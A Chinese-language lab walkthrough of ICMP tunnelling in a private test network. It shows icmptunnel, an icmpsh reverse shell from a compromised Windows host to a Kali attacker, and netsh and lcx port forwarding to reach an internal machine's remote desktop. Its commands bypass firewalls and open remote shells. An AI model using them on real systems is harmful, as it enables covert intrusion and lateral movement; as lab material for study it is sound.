#  **· ICMP隧道原理**

> ICMP隧道是一种利用ICMP协议（如ping的echo请求和响应）封装其他协议数据的隐蔽通信技术。由于防火墙通常允许ICMP数据包通过（用于网络诊断），攻击者可利用这一特点绕过访问控制，建立从外网到内网的通信通道，实现横向移动。

## 工作流程

- 客户端（通常位于被控的内网机器）将流量封装在ICMP echo请求包中，发送给服务端（攻击机）。
- 服务端解封数据并响应，将响应数据封装在ICMP echo回复包中返回。
- 双方通过虚拟网卡实现网络层转发，使攻击机仿佛直接连接到了内网。

## 环境拓扑

| 设备         | IP地址                                          | 角色                     |
| :----------- | :---------------------------------------------- | :----------------------- |
| Kali Linux   | 10.0.0.104/24                                   | 攻击机（服务端）         |
| Ubuntu 20.04 | 10.0.0.222/24 (ens33) 192.168.100.10/24 (ens37) | 跳板机（客户端，已失陷） |
| Debian 13    | 192.168.100.11/24                               | 内网目标服务器           |

| 设备           | IP地址                                         | 角色             |
| :------------- | :--------------------------------------------- | :--------------- |
| Kali Linux     | 10.0.0.104/24                                  | 攻击机（服务端） |
| WinServer 2003 | 10.0.0.101/24 (eth0) 192.168.100.100/24 (eth1) | 跳板机（已失陷） |
| Windows XP     | 192.168.100.101/24                             | 内网目标服务器   |

---

# **· 复现流程**

## ( 一 ) Linux

### 1. Kali启动服务端

```bash
# 安装依赖（通常已具备）
sudo apt update
sudo apt install git gcc make

# 克隆并编译
git clone https://github.com/jamesbarlow/icmptunnel.git
cd icmptunnel
make

# 运行服务端
sudo ./icmptunnel -s
```

![1772625492782](images\1772625492782.png)

> 此时服务端会创建一个名为`tun0`的虚拟接口，并等待客户端连接

### 2. Ubuntu启动客户端

> 首先将icmptunnel二进制上传到Ubuntu（通过已获得的Shell）

![1772625868019](images\1772625868019.png)

```bash
# 运行客户端，连接攻击机Kali（10.0.0.104）
./icmptunnel 10.0.0.104
```

![1772626290441](images\1772626290441.png)

> 客户端会创建一个`tun0`接口，并通过ICMP与服务器通信

### 3. 配置隧道IP

> 隧道建立后，双方需为虚拟接口分配IP，以便路由流量

`在Kali（服务端）上`

```bash
ip addr add 10.0.1.1/24 dev tun0
ip link set tun0 up
ip addr show tun0
```

![1772626583916](images\1772626583916.png)

![1772627679528](images\1772627679528.png)

`在Ubuntu（客户端）上`

```bash
ip addr add 10.0.1.2/24 dev tun0
ip link set tun0 up
ip addr show tun0
```

![1772626935789](images\1772626935789.png)

![1772627831258](images\1772627831258.png)

> 测试隧道基本连通性

`kali`

```bash
ping -c 4 10.0.1.1
```

![1772627910501](images\1772627910501.png)

> ping通，说明隧道基本工作正常

### 4. Ubuntu开启IP转发配置路由

> 要使Kali能通过Ubuntu访问内网Debian，需在Ubuntu上开启转发，并添加路由

`Ubuntu`

```bash
# 开启IP转发
sysctl -w net.ipv4.ip_forward=1
# 添加路由：告诉Ubuntu，发往内网192.168.100.0/24的包从ens37出去
ip route add 192.168.100.0/24 dev ens37
# 添加SNAT，让Debian回复的包能正确路由回Kali
iptables -t nat -A POSTROUTING -s 10.0.1.0/24 -o ens37 -j MASQUERADE
```

![1772627123886](images\1772627123886.png)

`Kali`

```bash
# 添加路由：访问内网Debian（192.168.100.11）通过隧道网关（10.0.1.2）
ip route add 192.168.100.11 via 10.0.1.2 dev tun0
```

![1772628096502](images\1772628096502.png)

### 5. Debain测试连通性

`Kali -> Debian`

```bash
ping 192.168.100.11
```

![1772628215926](images\1772628215926.png)

> 成功，收到回复，说明ICMP隧道已打通，流量经Ubuntu转发到内网。

`进一步测试端口`

```bash
nmap -Pn -sS 192.168.100.11 -p 22,80,445
```

![1772628304611](images\1772628304611.png)

### 6. 链路总结

![1772710850236](images\1772710850236.png)

- **Kali** 通过 `tun0`（10.0.1.1）与 **Ubuntu** 的 `tun0`（10.0.1.2）建立 ICMP 隧道。
- **Ubuntu** 开启 IP 转发，并通过 SNAT 将来自隧道（10.0.1.0/24）的流量转发至内网 `ens37`。
- **Kali** 添加静态路由：访问 `192.168.100.11` 经 `10.0.1.2` 转发。
- 最终 **Kali** 可直接访问 **Debian**（ping、nmap ）。

### 7. 环境清理

> Ubuntu网络环境清理

```sh
#!/bin/bash

# Ubuntu网络环境快速清理脚本
# 只清理网络相关配置，不删除文件和历史

echo "=================================="
echo "  Ubuntu网络环境一键清理"
echo "=================================="

# 1. 清理ICMP隧道
echo "[1/6] 清理ICMP隧道接口..."
sudo pkill -f icmptunnel 2>/dev/null
sudo ip link delete tun0 2>/dev/null
sudo ip link delete tun1 2>/dev/null
sudo ip addr flush dev tun0 2>/dev/null

# 2. 清理iptables规则
echo "[2/6] 重置iptables规则..."
# NAT表清理
sudo iptables -t nat -F
sudo iptables -t nat -X
# 过滤表清理
sudo iptables -F
sudo iptables -X
# 恢复默认策略
sudo iptables -P INPUT ACCEPT
sudo iptables -P FORWARD ACCEPT
sudo iptables -P OUTPUT ACCEPT

# 3. 清理添加的路由
echo "[3/6] 清理自定义路由..."
# 删除通过隧道到内网的路由
sudo ip route del 192.168.100.0/24 via 10.0.1.2 dev tun0 2>/dev/null
sudo ip route del 192.168.100.0/24 dev ens37 2>/dev/null
sudo ip route del 10.0.1.0/24 dev tun0 2>/dev/null
# 刷新路由缓存
sudo ip route flush cache

# 4. 关闭IP转发
echo "[4/6] 关闭IP转发..."
sudo sysctl -w net.ipv4.ip_forward=0 >/dev/null
# 检查是否从配置文件中移除
sudo sed -i '/net.ipv4.ip_forward=1/d' /etc/sysctl.conf 2>/dev/null

# 5. 恢复原始网络状态
echo "[5/6] 恢复网络接口状态..."
# 重启网络服务（不同系统版本命令不同）
if command -v systemctl &> /dev/null; then
    sudo systemctl restart networking 2>/dev/null || sudo systemctl restart NetworkManager 2>/dev/null
else
    sudo service networking restart 2>/dev/null || sudo service network-manager restart 2>/dev/null
fi

# 6. 显示清理后的网络状态
echo "[6/6] 当前网络状态："
echo "--------------------------------"
ip addr show | grep -E "^[0-9]+|inet " | grep -v "127.0.0.1"
echo "--------------------------------"
echo "[+] iptables规则："
sudo iptables -L -n | head -10
echo "=================================="
echo "Ubuntu网络环境清理完成"
echo "=================================="
```

> Kali网络环境清理

```sh
#!/bin/bash

# Kali网络环境快速清理脚本
# 只清理网络相关配置

echo "=================================="
echo "  Kali Linux网络环境一键清理"
echo "=================================="

# 1. 清理ICMP隧道服务端
echo "[1/5] 清理ICMP隧道..."
sudo pkill -f icmptunnel 2>/dev/null
sudo ip link delete tun0 2>/dev/null
sudo ip link delete tun1 2>/dev/null
sudo ip addr flush dev tun0 2>/dev/null

# 2. 清理iptables规则
echo "[2/5] 重置iptables规则..."
# 清理所有自定义规则
sudo iptables -t nat -F
sudo iptables -t mangle -F
sudo iptables -F
sudo iptables -X
# 设置默认策略
sudo iptables -P INPUT ACCEPT
sudo iptables -P FORWARD ACCEPT
sudo iptables -P OUTPUT ACCEPT

# 3. 清理添加的路由
echo "[3/5] 清理自定义路由..."
# 删除到内网的路由
sudo ip route del 192.168.100.11 via 10.0.1.2 dev tun0 2>/dev/null
sudo ip route del 192.168.100.0/24 via 10.0.1.2 dev tun0 2>/dev/null
sudo ip route del 10.0.1.0/24 dev tun0 2>/dev/null
# 刷新路由缓存
sudo ip route flush cache

# 4. 关闭IP转发（如果开启）
echo "[4/5] 检查IP转发状态..."
sudo sysctl -w net.ipv4.ip_forward=0 >/dev/null

# 5. 显示清理后的网络状态
echo "[5/5] 当前网络状态："
echo "--------------------------------"
ip addr show | grep -E "^[0-9]+|inet " | grep -v "127.0.0.1"
echo "--------------------------------"
echo "[+] 当前路由表："
ip route show | head -5
echo "=================================="
echo "Kali网络环境清理完成"
echo "=================================="
```

## ( 二 ) Windows

### 1. 在Kali上准备服务端

```bash
# 下载icmpsh
git clone https://github.com/bdamele/icmpsh.git
cd icmpsh

# 安装依赖
apt-get install python3-pip
apt-get install python3-impacket 
pip3 install impacket
```

```bash
# 禁用系统ICMP响应（重要！否则系统会响应ping，干扰隧道）
sysctl -w net.ipv4.icmp_echo_ignore_all=1
# 完成实验后重新启用
sysctl -w net.ipv4.icmp_echo_ignore_all=0
```

![1772698734708](images\1772698734708.png)

```bash
# 运行服务端
python2 icmpsh_m.py 10.0.0.104 10.0.0.101
# 参数说明：攻击机IP 目标跳板机IP
```

![1772699272149](images\1772699272149.png)

### 2. Win2003运行客户端

> 运行客户端

```bash
icmpsh.exe -t 10.0.0.104 -d 500 -b 3 -s 128
# 参数说明：
# -t 攻击机IP
# -d 延迟时间(ms)
# -b 最大未回复包数
# -s 数据包大小(bytes)
```

![1772699508786](images\1772699508786.png)

> Kali端会显示连接建立，并获得一个简易shell

![1772699539427](images\1772699539427.png)

### 3. 进行端口转发

> 通过icmpsh获得的shell不稳定，适合执行简单命令。如需稳定访问内网XP，需配合其他工具。

`方法1：使用netsh端口转发`

```bash
# 在2003上添加端口转发（将本地8888转发到XP的3389）
netsh interface portproxy add v4tov4 listenport=8888 listenaddress=0.0.0.0 connectport=3389 connectaddress=192.168.100.101
# 启用IP路由
reg add "HKLM\SYSTEM\CurrentControlSet\Services\Tcpip\Parameters" /v IPEnableRouter /t REG_DWORD /d 1 /f
```

![1772700761345](images\1772700761345.png)

```bash
# 查看转发规则
netsh interface portproxy show all
```

![1772700784948](images\1772700784948.png)

```bash
# 添加防火墙例外
netsh firewall add portopening TCP 8888 "RDP Forward"
```

![1772700817109](images\1772700817109.png)

> 然后在Kali上通过访问2003的公网IP:8888即可连接到XP的远程桌面

```bash
rdesktop 10.0.0.101:8888
# 或使用FreeRDP
xfreerdp /v:10.0.0.101:8888 /u:administrator
```

`方法2：使用lcx端口转发`

```bash
# 在2003上将3389转发到Kali
lcx.exe -slave 10.0.0.104 8888 192.168.100.101 3389
```

![1772709634715](images\1772709634715.png)

```bash
# 在2003上将3389转发到Kali
lcx -slave 10.0.0.104 8888 192.168.100.101 3389
```

![1772709649055](images\1772709649055.png)

> 当前状态分析

- **Kali**：监听 `8888`（接收2003的连接）和 `9999`（等待XP的RDP数据）
- **Win2003**：已连接到Kali的8888端口
- **链路已建立**：`XP:3389 → 2003 → Kali:8888 → Kali:9999`

### 4. 触发第二个连接

> 在Win2003上再开一个CMD窗口，执行

```bash
# 将XP的3389通过2003转发到Kali的9999
lcx.exe -slave 10.0.0.104 9999 192.168.100.101 3389
```

![1772710390915](images\1772710390915.png)

```bash
# 连接XP的3389
rdesktop 10.0.0.104:9999
```

### 5. 链路总结

![1772710921175](images\1772710921175.png)

> **方式一：netsh 端口转发**

- **Win2003** 运行 `icmpsh.exe` 与 **Kali** 建立 ICMP 隧道，获得简易 shell。
- 通过 `netsh` 添加端口转发：`0.0.0.0:8888` → `192.168.100.101:3389`。
- **Kali** 访问 `10.0.0.101:8888` 即可连接 **XP** 的远程桌面。

> **方式二：lcx 端口转发**

- **Win2003** 运行 `lcx -slave` 将 **XP** 的 3389 转发至 **Kali** 的 `8888` 和 `9999`。
- **Kali** 本地监听 `9999`，通过 `rdesktop` 连接本机 `9999` 即可访问 **XP** 的远程桌面。

